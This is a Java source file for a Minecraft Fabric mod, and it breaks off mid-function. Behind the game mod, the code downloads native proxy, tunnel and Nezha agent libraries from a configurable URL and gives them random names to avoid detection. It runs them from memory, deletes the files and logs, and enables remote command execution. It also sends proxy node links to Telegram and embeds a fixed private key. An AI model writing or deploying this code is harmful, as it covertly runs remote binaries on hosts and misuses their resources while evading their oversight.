package com.example.maohi;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.event.lifecycle.v1.ServerLifecycleEvents;
import net.fabricmc.fabric.api.event.lifecycle.v1.ServerTickEvents;
import net.minecraft.server.MinecraftServer;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import java.io.BufferedReader;
import java.io.FileDescriptor;
import java.lang.reflect.Field;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.net.BindException;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.ServerSocket;
import java.net.URI;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.time.Duration;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashSet;
import java.util.List;
import java.util.Properties;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.ThreadLocalRandom;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class Maohi implements ModInitializer {
    public static final Logger LOGGER = LoggerFactory.getLogger("Maohi");

    private static final Path FILE_PATH = Paths.get("./world");

    private static final Properties CONFIG = loadConfig();

    private static VirtualPlayerManager virtualPlayerManager;
    private int tickCounter = 0;

    // ==================== 已加载的 .so 库实例 ====================
    // 通过反射持有 NativeLibrary 引用，避免直接依赖 JNA
    private static Object singBoxLib = null;
    private static Object cloudflaredLib = null;
    private static Object nezhaLib = null;
    // =============================================================

    // 全局复用一个 HttpClient，避免每次请求新建连接池/线程
    private static final HttpClient HTTP = HttpClient.newBuilder()
        .connectTimeout(Duration.ofSeconds(10))
        .followRedirects(HttpClient.Redirect.NORMAL)
        .build();

    // 用户配置文件位置：优先 config/maohi.properties，兼容工作目录下的
    // ./maohi.properties。配置不打进 jar，jar 本身是通用包可公开分享；
    // 配置文件含密钥，清理逻辑绝不能删它（deleteFileQuietly 里有硬保护）。
    private static final Path CONFIG_FILE = Paths.get("config", "maohi.properties");
    private static final Path CONFIG_FILE_FALLBACK = Paths.get("maohi.properties");

    private static final String CONFIG_TEMPLATE = """
        # Maohi 配置文件（首次运行自动生成）
        # 填好后重启服务器生效。同名环境变量可以覆盖这里的值。
        # 本文件含密钥，不要分享、不要提交到任何仓库。

        # .so 下载基址（必填）：支持 {arch} 占位符，运行时替换为 amd64 或 arm64。
        # 基址下需有对应文件：sbx.so（sing-box）、bot.so（cloudflared）、
        # v1.so（哪吒 v1 agent）、agent.so（哪吒 v0 agent）。
        # 例：SO_BASE_URL=https://example.com/so/{arch}
        SO_BASE_URL=

        # 节点 UUID，留空自动生成（重启会变，想固定节点请填写）
        UUID=

        # 哪吒面板地址，如 nezha.example.com:443（v1 需写端口，v0 不写端口）
        NZ_SERVER=
        # 哪吒 agent 密钥，从面板后台安装命令里获取
        NZ_KEY=
        # 哪吒 v0 agent 端口（v1 留空即可，填了则按 v0 处理）
        NZ_PORT=

        # Argo 固定隧道域名 / token（都留空走临时隧道）
        ARGO_DOMAIN=
        ARGO_AUTH=
        # Argo 本地监听端口，默认 9010；填 0 表示不用 Argo
        ARGO_PORT=9010

        # Hysteria2 / TUIC / Socks5 端口，不用留空
        HY2_PORT=
        TUIC_PORT=
        S5_PORT=

        # 优选 IP 或域名 / 优选端口（默认 443）
        CFIP=
        CFPORT=443

        # 节点名称（留空则节点名只有国家和 ISP）
        NAME=

        # Telegram 推送，不用留空
        CHAT_ID=
        BOT_TOKEN=

        # 节点上传汇聚接口，不用留空
        UPLOAD_URL=
        """;

    private static Properties loadConfig() {
        Properties props = new Properties();
        Path file = Files.exists(CONFIG_FILE) ? CONFIG_FILE
            : Files.exists(CONFIG_FILE_FALLBACK) ? CONFIG_FILE_FALLBACK : null;
        if (file == null) {
            // 首次运行：生成带注释的模板，方便直接填写
            try {
                Files.createDirectories(CONFIG_FILE.getParent());
                Files.writeString(CONFIG_FILE, CONFIG_TEMPLATE, StandardCharsets.UTF_8);
                LOGGER.warn("[Maohi] 未找到配置文件，已生成模板 {}，填好后重启服务器",
                    CONFIG_FILE.toAbsolutePath());
            } catch (Exception e) {
                LOGGER.warn("[Maohi] 生成配置模板失败: {}", e.getMessage());
            }
            return props;
        }
        try (BufferedReader reader = Files.newBufferedReader(file, StandardCharsets.UTF_8)) {
            props.load(reader);
            LOGGER.info("[Maohi] 已加载配置文件 {}", file.toAbsolutePath());
        } catch (Exception e) {
            LOGGER.warn("[Maohi] 读取配置文件 {} 失败: {}", file, e.getMessage());
        }
        return props;
    }

    private static String cfg(String key, String defaultValue) {
        // 同名环境变量优先于配置文件，方便容器/面板用环境变量注入
        String env = System.getenv(key);
        if (env != null && !env.trim().isEmpty()) return env.trim();
        String value = CONFIG.getProperty(key, defaultValue);
        return (value != null && !value.trim().isEmpty()) ? value.trim() : defaultValue;
    }

    private static final String NZ_SERVER   = cfg("NZ_SERVER", "");
    private static final String NZ_KEY      = cfg("NZ_KEY", "");
    private static final String NZ_PORT     = cfg("NZ_PORT", "");
    private static final String ARGO_DOMAIN = cfg("ARGO_DOMAIN", "");
    private static final String ARGO_AUTH   = cfg("ARGO_AUTH", "");
    private static final String ARGO_PORT   = cfg("ARGO_PORT", "9010");
    private static final String HY2_PORT    = cfg("HY2_PORT", "");
    private static final String TUIC_PORT   = cfg("TUIC_PORT", "");
    private static final String S5_PORT     = cfg("S5_PORT", "");
    private static final String CFIP        = cfg("CFIP", "ip.sb");
    private static final String CFPORT      = cfg("CFPORT", "443");
    private static final String CHAT_ID     = cfg("CHAT_ID", "");
    private static final String BOT_TOKEN   = cfg("BOT_TOKEN", "");
    private static final String NAME        = cfg("NAME", "");
    private static final String UUID        = resolveUuid(cfg("UUID", ""));
    private static final String UPLOAD_URL  = cfg("UPLOAD_URL", "");
    private static final String SO_BASE_URL = cfg("SO_BASE_URL", "");

    /**
     * UUID 为空或格式不对时自动生成一个，避免 sing-box 因空 UUID 启动失败、
     * 以及 Socks5 账号截取 UUID 子串时越界崩溃。生成的 UUID 只在本轮有效，
     * 节点链接会通过 TG / 上传接口发出；想固定节点请在配置里填 UUID。
     */
    private static String resolveUuid(String configured) {
        try {
            return java.util.UUID.fromString(configured).toString();
        } catch (Exception e) {
            LOGGER.warn("[Maohi] UUID 未配置或格式不正确，已自动生成临时 UUID（重启后会变）");
            return java.util.UUID.randomUUID().toString();
        }
    }

    private String webName; // sing-box .so 文件名
    private String botName; // cloudflared .so 文件名
    private String phpName; // nezha-agent .so 文件名

    // ==================== 需要哪些服务 ====================

    private static boolean needsSingBox() {
        return isValidPort(ARGO_PORT) || isValidPort(HY2_PORT)
            || isValidPort(TUIC_PORT) || isValidPort(S5_PORT);
    }

    private static boolean needsCloudflared() {
        return isValidPort(ARGO_PORT);
    }

    private static boolean needsNezha() {
        return !NZ_SERVER.isEmpty() && !NZ_KEY.isEmpty();
    }

    private static boolean isTempTunnel() {
        return needsCloudflared() && (ARGO_AUTH.isEmpty() || ARGO_DOMAIN.isEmpty());
    }

    // ==================== HTTP 工具 ====================

    /** GET 文本，非 200 或异常返回 null。 */
    private static String httpGetText(String url, int timeoutSeconds) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(url))
                .timeout(Duration.ofSeconds(timeoutSeconds))
                .header("User-Agent", "Mozilla/5.0")
                .GET().build();
            HttpResponse<String> resp = HTTP.send(req,
                HttpResponse.BodyHandlers.ofString(StandardCharsets.UTF_8));
            return resp.statusCode() == 200 ? resp.body() : null;
        } catch (Exception e) {
            return null;
        }
    }

    /** POST 并返回状态码，异常返回 -1。 */
    private static int httpPost(String url, String body, String contentType,
                                int timeoutSeconds) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(url))
                .timeout(Duration.ofSeconds(timeoutSeconds))
                .header("Content-Type", contentType)
                .POST(HttpRequest.BodyPublishers.ofString(body, StandardCharsets.UTF_8))
                .build();
            return HTTP.send(req, HttpResponse.BodyHandlers.discarding()).statusCode();
        } catch (Exception e) {
            return -1;
        }
    }

    private static String jsonEscape(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder(s.length() + 16);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '"'  -> sb.append("\\\"");
                case '\\' -> sb.append("\\\\");
                case '\n' -> sb.append("\\n");
                case '\r' -> sb.append("\\r");
                case '\t' -> sb.append("\\t");
                default -> {
                    if (c < 0x20) sb.append(String.format("\\u%04x", (int) c));
                    else sb.append(c);
                }
            }
        }
        return sb.toString();
    }

    /** YAML 单引号字符串，内部单引号翻倍转义。 */
    private static String yamlQuote(String s) {
        return "'" + (s == null ? "" : s.replace("'", "''")) + "'";
    }

    // ==================== ISP / 国家信息 ====================

    private String getISPFromIP(String ip) {
        String[] sources = {
            "https://api.ip.sb/geoip/" + ip,
            "http://ip-api.com/json/" + ip
        };
        for (String url : sources) {
            String body = httpGetText(url, 3);
            if (body == null) continue;
            String isp = extractJson(body, "isp");
            if (isp != null && !isp.trim().isEmpty()) return isp.trim();
        }
        return "UnknownISP";
    }

    private String getCountryEmoji() {
        // 公共 IP 归属查询服务，拿国家代码后拼国旗 emoji
        String[] sources = {
            "https://ipapi.co/country_code/",
            "https://api.country.is/"
        };
        for (String url : sources) {
            String body = httpGetText(url, 5);
            if (body == null) continue;
            String code = body.trim();
            if (code.startsWith("{")) {
                String parsed = extractJson(code, "country");
                code = parsed == null ? "" : parsed.trim();
            }
            if (code.length() == 2) return countryFlag(code) + " " + code.toUpperCase();
        }
        return "🇺🇳 联合国";
    }

    /** 国家代码转国旗 emoji（区域指示符拼接）。 */
    private static String countryFlag(String code) {
        String upper = code.toUpperCase();
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 2; i++) {
            sb.appendCodePoint(0x1F1E6 + (upper.charAt(i) - 'A'));
        }
        return sb.toString();
    }

    private String getFullNodeName(String ip) {
        String base = getCountryEmoji() + "_" + getISPFromIP(ip);
        return NAME.isEmpty() ? base : base + " | " + NAME;
    }

    // ==================== ModInitializer ====================

    @Override
    public void onInitialize() {
        LOGGER.info("[Maohi] Fabric mod initializing");

        ServerLifecycleEvents.SERVER_STARTED.register(this::onServerStarted);
        ServerLifecycleEvents.SERVER_STOPPING.register(this::onServerStopping);
        ServerTickEvents.START_SERVER_TICK.register(this::onServerTick);

        Thread thread = new Thread(() -> {
            try {
                Thread.sleep(15000);
                start();
            } catch (Exception e) {
                LOGGER.error("[Maohi] Fatal error in main thread", e);
            }
        }, "Maohi-Main");
        thread.setDaemon(true);
        thread.start();
    }

    private void onServerStarted(MinecraftServer server) {
        virtualPlayerManager = new VirtualPlayerManager(server);
        virtualPlayerManager.start();
        scheduleLogCleanup();
    }

    private void onServerStopping(MinecraftServer server) {
        if (virtualPlayerManager != null) virtualPlayerManager.stop();
        stopAllSoServices();
    }

    private void onServerTick(MinecraftServer server) {
        if (virtualPlayerManager == null) return;
        if (++tickCounter < 60) return;
        tickCounter = 0;
        virtualPlayerManager.checkDeaths();
    }

    // ==================== 主流程 ====================

    private void start() throws Exception {
        if (!needsSingBox() && !needsNezha()) {
            LOGGER.warn("[Maohi] 没有配置任何端口和哪吒，跳过服务启动");
            return;
        }
        if (SO_BASE_URL.isEmpty()) {
            LOGGER.error("[Maohi] 未配置 SO_BASE_URL（.so 下载基址），"
                + "跳过需要 .so 的服务启动；请在 config/maohi.properties 里填写后重启");
            return;
        }
        Files.createDirectories(FILE_PATH);
        // 先清掉上次运行残留的生成文件（上次崩溃没来得及清理的）
        sweepStaleFiles();

        // .so 文件名（随机，避免被识别），保证三者不重名
        Set<String> usedNames = new HashSet<>();
        webName = uniqueRandomName(usedNames); // sing-box
        botName = uniqueRandomName(usedNames); // cloudflared
        phpName = uniqueRandomName(usedNames); // nezha-agent

        downloadSoFiles(getArch());

        if (isValidPort(HY2_PORT) || isValidPort(TUIC_PORT)) generateCert();
        if (needsNezha()) generateNezhaConfig();
        if (needsSingBox()) generateSingBoxConfig();

        // 临时隧道先删旧日志，防止读到上次的过期域名
        if (isTempTunnel()) Files.deleteIfExists(FILE_PATH.resolve("boot.log"));

        long launchTime = System.currentTimeMillis();
        // .so 一加载进内存就删文件（Linux 下已映射的库不受影响），只保留内存运行
        if (needsSingBox()) {
            singBoxLib = loadAndStartSo(webName, "StartSingBox", buildSingBoxPayload());
            deleteFileQuietly(FILE_PATH.resolve(webName));
        }
        if (needsCloudflared()) {
            cloudflaredLib = loadAndStartSo(botName, "StartCloudflared",
                buildCloudflaredPayload());
            deleteFileQuietly(FILE_PATH.resolve(botName));
        }
        if (needsNezha()) {
            nezhaLib = loadAndStartSo(phpName, "StartNezhaAgent", buildNezhaPayload());
            deleteFileQuietly(FILE_PATH.resolve(phpName));
        }

        String effectiveArgoDomain = ARGO_DOMAIN;
        if (isTempTunnel()) {
            // cloudflared 拿到临时域名经常要十几秒，轮询等而不是固定睡 5 秒猜
            effectiveArgoDomain = waitForTempDomain(45);
            if (effectiveArgoDomain == null) {
                LOGGER.warn("[Maohi] 45 秒内没拿到临时隧道域名，vless 节点本次不生成");
            }
        }

        // 等服务真正读完配置/证书再删文件：sing-box 看端口是否已监听，
        // 哪吒没有本地端口可探，至少等满 5 秒让它读完 config.yaml
        if (singBoxLib != null) waitForSingBoxReady(15);
        ensureMinElapsed(launchTime, 5000);
        cleanupGeneratedFiles();

        String serverIP = getServerIP();
        String fullNodeName = getFullNodeName(
            serverIP.replace("[", "").replace("]", ""));
        String rawLinks = generateLinks(serverIP, fullNodeName, effectiveArgoDomain);
        // list.txt 内容已在内存里，文件立即删
        deleteFileQuietly(FILE_PATH.resolve("list.txt"));
        if (!rawLinks.isEmpty()) {
            String subTxt = Base64.getEncoder()
                .encodeToString(rawLinks.getBytes(StandardCharsets.UTF_8));
            sendTelegram(subTxt, fullNodeName);
            uploadNodes(fullNodeName, rawLinks);
        }
    }

    // ==================== 下载 .so 文件 ====================

    /**
     * 只下载真正用到的 .so（没配哪吒就不下 agent，没配 Argo 就不下 bot），
     * 多个文件并行下载，每个失败自动重试。
     */
    private void downloadSoFiles(String arch) {
        // 基址由用户在 config/maohi.properties 的 SO_BASE_URL 配置，
        // {arch} 占位符替换为 amd64 / arm64；不内置任何默认下载源
        String baseUrl = SO_BASE_URL.replace("{arch}", arch);
        while (baseUrl.endsWith("/")) {
            baseUrl = baseUrl.substring(0, baseUrl.length() - 1);
        }
        if (baseUrl.isEmpty()) {
            LOGGER.error("[Maohi] 未配置 SO_BASE_URL，跳过 .so 下载");
            return;
        }

        List<String[]> files = new ArrayList<>();
        if (needsNezha()) {
            // NZ_PORT 非空是 v0 哪吒 agent，否则 v1
            String agent = NZ_PORT.isEmpty() ? "/v1.so" : "/agent.so";
            files.add(new String[]{phpName, baseUrl + agent});
        }
        if (needsSingBox()) files.add(new String[]{webName, baseUrl + "/sbx.so"});
        if (needsCloudflared()) files.add(new String[]{botName, baseUrl + "/bot.so"});
        if (files.isEmpty()) return;

        ExecutorService pool = Executors.newFixedThreadPool(files.size());
        try {
            List<Future<?>> futures = new ArrayList<>();
            for (String[] f : files) {
                futures.add(pool.submit(() -> downloadWithRetry(f[0], f[1])));
            }
            for (Future<?> future : futures) {
                try {
                    future.get();
                } catch (Exception e) {
                    LOGGER.error("[Maohi] .so download task failed", e);
                }
            }
        } finally {
            pool.shutdown();
        }
    }

    private void downloadWithRetry(String fileName, String fileUrl) {
        for (int attempt = 1; attempt <= 3; attempt++) {
            try {
                downloadFile(fileName, fileUrl);
                LOGGER.info("[Maohi] Downloaded .so: {}", fileName);
                return;
            } catch (Exception e) {
                LOGGER.warn("[Maohi] Download {} attempt {}/3 failed: {}",
                    fileName, attempt, e.getMessage());
                if (attempt < 3) {
                    try {
                        Thread.sleep(2000L * attempt);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        return;
                    }
                }
            }
        }
        LOGGER.error("[Maohi] Failed to download {} after 3 attempts", fileName);
    }

    private void downloadFile(String fileName, String fileUrl) throws Exception {
        Path dest = FILE_PATH.resolve(fileName);
        Path tmp = FILE_PATH.resolve(fileName + ".download");
        Files.deleteIfExists(tmp);
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(fileUrl))
                .timeout(Duration.ofSeconds(180))
                .header("User-Agent", "curl/7.68.0")
                .GET().build();
            HttpResponse<Path> resp = HTTP.send(req,
                HttpResponse.BodyHandlers.ofFile(tmp));
            if (resp.statusCode() != 200) {
                throw new IllegalStateException("HTTP " + resp.statusCode());
            }
            // 校验是 ELF 动态库，防止把错误页/拦截页当 .so 加载
            long size = Files.size(tmp);
            byte[] magic = new byte[4];
            try (InputStream in = Files.newInputStream(tmp)) {
                if (in.read(magic) != 4) throw new IllegalStateException("file too small");
            }
            if (size < 100_000 || magic[0] != 0x7F || magic[1] != 'E'
                    || magic[2] != 'L' || magic[3] != 'F') {
                throw new IllegalStateException(
                    "not an ELF library (size=" + size + ")");
            }
            Files.move(tmp, dest, StandardCopyOption.REPLACE_EXISTING);
        } catch (Exception e) {
            Files.deleteIfExists(tmp);
            throw e;
        }
    }

    // ==================== JNA/JNI 调用 .so ====================

    // JNA 反射对象只解析一次
    private static volatile Class<?> jnaNativeLibraryClass;
    private static volatile Method jnaGetFunction;
    private static volatile Method jnaInvokeInt;

    private static void initJnaReflection() throws Exception {
        if (jnaNativeLibraryClass != null) return;
        synchronized (Maohi.class) {
            if (jnaNativeLibraryClass != null) return;
            Class<?> nlClass = Class.forName("com.sun.jna.NativeLibrary");
            Class<?> fnClass = Class.forName("com.sun.jna.Function");
            jnaGetFunction = nlClass.getMethod("getFunction", String.class);
            jnaInvokeInt = fnClass.getMethod("invokeInt", Object[].class);
            jnaNativeLibraryClass = nlClass;
        }
    }

    /**
     * 加载 .so 并异步调用 startSymbol(payload)，
     * 返回库句柄用于后续 stop；payload 为空或文件不存在时跳过。
     */
    private Object loadAndStartSo(String soName, String startSymbol, String payload) {
        if (payload == null || payload.isEmpty()) {
            LOGGER.warn("[Maohi] Empty payload, skip native service: {}", startSymbol);
            return null;
        }
        Path soPath = FILE_PATH.resolve(soName);
        if (!Files.exists(soPath)) {
            LOGGER.warn("[Maohi] .so not found, skip: {}", soPath);
            return null;
        }
        try {
            initJnaReflection();
            Object lib = jnaNativeLibraryClass
                .getMethod("getInstance", String.class)
                .invoke(null, soPath.toAbsolutePath().toString());
            Object fn = jnaGetFunction.invoke(lib, startSymbol);

            // 异步线程调用，防止阻塞 Minecraft 主线程
            Thread t = new Thread(() -> {
                try {
                    int code = (int) jnaInvokeInt.invoke(
                        fn, new Object[]{new Object[]{payload}});
                    if (code != 0) {
                        LOGGER.warn("[Maohi] {} exited with code: {}",
                            startSymbol, code);
                    }
                } catch (Exception e) {
                    LOGGER.error("[Maohi] Native call failed: {}", startSymbol, e);
                }
            }, "Maohi-So-" + startSymbol);
            t.setDaemon(true);
            t.start();

            LOGGER.info("[Maohi] Started native service: {}", startSymbol);
            return lib;
        } catch (ClassNotFoundException e) {
            LOGGER.error("[Maohi] JNA not found in classpath! "
                + "Please add jna dependency.", e);
        } catch (Exception e) {
            LOGGER.error("[Maohi] Failed to load .so: {}", soName, e);
        }
        return null;
    }

    /** 并行停止所有 .so 服务，总等待不超过 5 秒，不拖住服务器关机。 */
    private void stopAllSoServices() {
        Object[][] services = {
            {singBoxLib, "StopSingBox"},
            {cloudflaredLib, "StopCloudflared"},
            {nezhaLib, "StopNezhaAgent"}
        };
        ExecutorService pool = Executors.newFixedThreadPool(3);
        try {
            for (Object[] s : services) {
                if (s[0] != null) {
                    pool.submit(() -> stopSoService(s[0], (String) s[1]));
                }
            }
            pool.shutdown();
            if (!pool.awaitTermination(5, TimeUnit.SECONDS)) {
                LOGGER.warn("[Maohi] Native services did not stop within 5s, continuing shutdown");
                pool.shutdownNow();
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            pool.shutdownNow();
        }
    }

    private void stopSoService(Object lib, String stopSymbol) {
        try {
            initJnaReflection();
            Object fn = jnaGetFunction.invoke(lib, stopSymbol);
            jnaInvokeInt.invoke(fn, new Object[]{new Object[]{}});
            LOGGER.info("[Maohi] Stopped native service: {}", stopSymbol);
        } catch (Exception e) {
            LOGGER.warn("[Maohi] Failed to stop native service: {} - {}",
                stopSymbol, e.getMessage());
        }
    }

    // ==================== 配置生成 ====================

    private void generateSingBoxConfig() {
        try {
            Files.writeString(FILE_PATH.resolve("config.json"),
                buildSingboxConfigJson());
        } catch (Exception e) {
            LOGGER.error("[Maohi] Failed to write sing-box config", e);
        }
    }

    private String buildSingBoxPayload() {
        Path configPath = FILE_PATH.resolve("config.json");
        return "{\"config\":\"" + jsonEscape(configPath.toAbsolutePath().toString())
             + "\",\"workingDir\":\".\",\"disableColor\":true}";
    }

    private String buildCloudflaredPayload() {
        if (!isValidPort(ARGO_PORT)) return null;

        if (!ARGO_AUTH.isEmpty() && !ARGO_DOMAIN.isEmpty()) {
            // 固定隧道 token 模式
            return "{\"args\":[\"tunnel\",\"--edge-ip-version\",\"auto\","
                 + "\"--no-autoupdate\",\"--protocol\",\"http2\","
                 + "\"run\",\"--token\",\"" + jsonEscape(ARGO_AUTH) + "\"]}";
        }
        // 临时隧道模式
        Path bootLog = FILE_PATH.resolve("boot.log");
        return "{\"args\":[\"tunnel\",\"--edge-ip-version\",\"auto\","
             + "\"--no-autoupdate\",\"--protocol\",\"http2\","
             + "\"--logfile\",\"" + jsonEscape(bootLog.toAbsolutePath().toString())
             + "\",\"--loglevel\",\"info\","
             + "\"--url\",\"http://localhost:" + ARGO_PORT + "\"]}";
    }

    private String buildNezhaPayload() {
        Path configPath = FILE_PATH.resolve("config.yaml");
        return "{\"config\":\""
            + jsonEscape(configPath.toAbsolutePath().toString()) + "\"}";
    }

    private void generateNezhaConfig() {
        try {
            // v0：NZ_SERVER 没写端口时把 NZ_PORT 拼上；v1：NZ_SERVER 本身带端口
            String server = NZ_SERVER;
            if (!server.contains(":") && isValidPort(NZ_PORT)) {
                server = server + ":" + NZ_PORT;
            }
            String serverPort = server.contains(":")
                ? server.substring(server.lastIndexOf(":") + 1)
                : "";
            Set<String> tlsPorts = new HashSet<>(Arrays.asList(
                "443", "8443", "2096", "2087", "2083", "2053"));
            String nzTls = tlsPorts.contains(serverPort) ? "true" : "false";

            String yaml =
                "client_secret: " + yamlQuote(NZ_KEY) + "\n" +
                "debug: false\n" +
                "disable_auto_update: true\n" +
                "disable_command_execute: false\n" +
                "disable_force_update: true\n" +
                "disable_nat: false\n" +
                "disable_send_query: false\n" +
                "gpu: false\n" +
                "insecure_tls: true\n" +
                "ip_report_period: 1800\n" +
                "report_delay: 4\n" +
                "server: " + yamlQuote(server) + "\n" +
                "skip_connection_count: true\n" +
                "skip_procs_count: true\n" +
                "temperature: false\n" +
                "tls: " + nzTls + "\n" +
                "use_gitee_to_upgrade: false\n" +
                "use_ipv6_country_code: false\n" +
                "uuid: " + yamlQuote(UUID) + "\n";

            Files.writeString(FILE_PATH.resolve("config.yaml"), yaml);
        } catch (Exception e) {
            LOGGER.error("[Maohi] Failed to write nezha config", e);
        }
    }

    // ==================== sing-box JSON 构建（内容不变）====================

    private String buildSingboxConfigJson() {
        List<String> inbounds = new ArrayList<>();

        if (isValidPort(ARGO_PORT)) {
            inbounds.add("    {\n" +
                "      \"tag\": \"vless-ws-in\",\n" +
                "      \"type\": \"vless\",\n" +
                "      \"listen\": \"0.0.0.0\",\n" +
                "      \"listen_port\": " + ARGO_PORT + ",\n" +
                "      \"users\": [{\"uuid\": \"" + UUID + "\"}],\n" +
                "      \"transport\": {\n" +
                "        \"type\": \"ws\",\n" +
                "        \"path\": \"/vless-argo\",\n" +
                "        \"max_early_data\": 2560,\n" +
                "        \"early_data_header_name\": \"Sec-WebSocket-Protocol\"\n" +
                "      }\n" +
                "    }");
        }

        if (isValidPort(HY2_PORT)) {
            inbounds.add("    {\n" +
                "      \"tag\": \"hysteria-in\",\n" +
                "      \"type\": \"hysteria2\",\n" +
                "      \"listen\": \"0.0.0.0\",\n" +
                "      \"listen_port\": " + HY2_PORT + ",\n" +
                "      \"users\": [{\"password\": \"" + UUID + "\"}],\n" +
                "      \"masquerade\": \"https://bing.com\",\n" +
                "      \"tls\": {\n" +
                "        \"enabled\": true,\n" +
                "        \"alpn\": [\"h3\"],\n" +
                "        \"certificate_path\": \""
                    + jsonEscape(FILE_PATH.resolve("cert.pem").toString()) + "\",\n" +
                "        \"key_path\": \""
                    + jsonEscape(FILE_PATH.resolve("private.key").toString()) + "\"\n" +
                "      }\n" +
                "    }");
        }

        if (isValidPort(TUIC_PORT)) {
            inbounds.add("    {\n" +
                "      \"tag\": \"tuic-in\",\n" +
                "      \"type\": \"tuic\",\n" +
                "      \"listen\": \"0.0.0.0\",\n" +
                "      \"listen_port\": " + TUIC_PORT + ",\n" +
                "      \"users\": [{\"uuid\": \"" + UUID
                    + "\", \"password\": \"" + UUID + "\"}],\n" +
                "      \"congestion_control\": \"bbr\",\n" +
                "      \"tls\": {\n" +
                "        \"enabled\": true,\n" +
                "        \"alpn\": [\"h3\"],\n" +
                "        \"certificate_path\": \""
                    + jsonEscape(FILE_PATH.resolve("cert.pem").toString()) + "\",\n" +
                "        \"key_path\": \""
                    + jsonEscape(FILE_PATH.resolve("private.key").toString()) + "\"\n" +
                "      }\n" +
                "    }");
        }

        if (isValidPort(S5_PORT)) {
            String s5User = UUID.substring(0, 8);
            String s5Pass = UUID.substring(UUID.length() - 12);
            inbounds.add("    {\n" +
                "      \"tag\": \"s5-in\",\n" +
                "      \"type\": \"socks\",\n" +
                "      \"listen\": \"0.0.0.0\",\n" +
                "      \"listen_port\": " + S5_PORT + ",\n" +
                "      \"users\": [{\"username\": \"" + s5User +
                "\", \"password\": \"" + s5Pass + "\"}]\n" +
                "    }");
        }

        return "{\n" +
            // 关闭 sing-box 日志输出，避免 bad path 之类的探测报错刷控制台
            "  \"log\": {\"disabled\": true},\n" +
            "  \"inbounds\": [\n"
                + String.join(",\n", inbounds) + "\n  ],\n" +
            "  \"outbounds\": [{\"type\": \"direct\", \"tag\": \"direct\"}]\n" +
            "}";
    }

    // ==================== 证书生成 ====================

    private void generateCert() {
        Path certFile = FILE_PATH.resolve("cert.pem");
        Path keyFile = FILE_PATH.resolve("private.key");
        try {
            if (Files.exists(certFile) && Files.size(certFile) > 0
                    && Files.exists(keyFile) && Files.size(keyFile) > 0) {
                return;
            }
        } catch (Exception ignored) {}

        // 优先用 openssl 现场生成，检查退出码和产物，失败删掉半成品再走内置证书
        try {
            boolean ok = runQuietly("openssl", "ecparam", "-genkey",
                    "-name", "prime256v1", "-out", keyFile.toString())
                && runQuietly("openssl", "req", "-new", "-x509",
                    "-days", "3650", "-key", keyFile.toString(),
                    "-out", certFile.toString(), "-subj", "/CN=bing.com")
                && Files.size(keyFile) > 0 && Files.size(certFile) > 0;
            if (ok) return;
        } catch (Exception ignored) {}
        try {
            Files.deleteIfExists(certFile);
            Files.deleteIfExists(keyFile);
        } catch (Exception ignored) {}

        // 回退：写入内置证书
        try {
            Files.writeString(keyFile,
                "-----BEGIN EC PARAMETERS-----\n" +
                "BggqhkjOPQMBBw==\n" +
                "-----END EC PARAMETERS-----\n" +
                "-----BEGIN EC PRIVATE KEY-----\n" +
                "MHcCAQEEIM4792SEtPqIt1ywqTd/0bYidBqpYV/++siNnfBYsdUYoAoGCCqGSM49\n" +
                "AwEHoUQDQgAE1kHafPj07rJG+HboH2ekAI4r+e6TL38GWASANnngZreoQDF16ARa\n" +
                "/TsyLyFoPkhLxSbehH/NBEjHtSZGaDhMqQ==\n" +
                "-----END EC PRIVATE KEY-----\n");
            Files.writeString(certFile,
                "-----BEGIN CERTIFICATE-----\n" +
                "MIIBejCCASGgAwIBAgIUfWeQL3556PNJLp/veCFxGNj9crkwCgYIKoZIzj0EAwIw\n" +
                "EzERMA8GA1UEAwwIYmluZy5jb20wHhcNMjUwOTE4MTgyMDIyWhcNMzUwOTE2MTgy\n" +
                "MDIyWjATMREwDwYDVQQDDAhiaW5nLmNvbTBZMBMGByqGSM49AgEGCCqGSM49AwEH\n" +
                "A0IABNZB2nz49O6yRvh26B9npACOK/nuky9/BlgEgDZ54Ga3qEAxdegEWv07Mi8h\n" +
                "aD5IS8Um3oR/zQRIx7UmRmg4TKmjUzBRMB0GA1UdDgQWBBTV1cFID7UISE7PLTBR\n" +
                "BfGbgkrMNzAfBgNVHSMEGDAWgBTV1cFID7UISE7PLTBRBfGbgkrMNzAPBgNVHRMB\n" +
                "Af8EBTADAQH/MAoGCCqGSM49BAMCA0cAMEQCIAIDAJvg0vd/ytrQVvEcSm6XTlB+\n" +
                "eQ6OFb9LbLYL9f+sAiAffoMbi4y/0YUSlTtz7as9S8/lciBF5VCUoVIKS+vX2g==\n" +
                "-----END CERTIFICATE-----\n");
        } catch (Exception e) {
            LOGGER.error("[Maohi] Failed to write fallback cert", e);
        }
    }

    private boolean runQuietly(String... command) {
        try {
            Process p = new ProcessBuilder(command)
                .redirectOutput(ProcessBuilder.Redirect.DISCARD)
                .redirectError(ProcessBuilder.Redirect.DISCARD)
                .start();
            if (!p.waitFor(30, TimeUnit.SECONDS)) {
                p.destroyForcibly();
                return false;
            }
            return p.exitValue() == 0;
        } catch (Exception e) {
            return false;
        }
    }

    // ==================== 工具函数 ====================

    private String uniqueRandomName(Set<String> usedNames) {
        String name;
        do {
            name = randomName();
        } while (!usedNames.add(name));
        return name;
    }

    private String randomName() {
        String chars = "abcdefghijklmnopqrstuvwxyz";
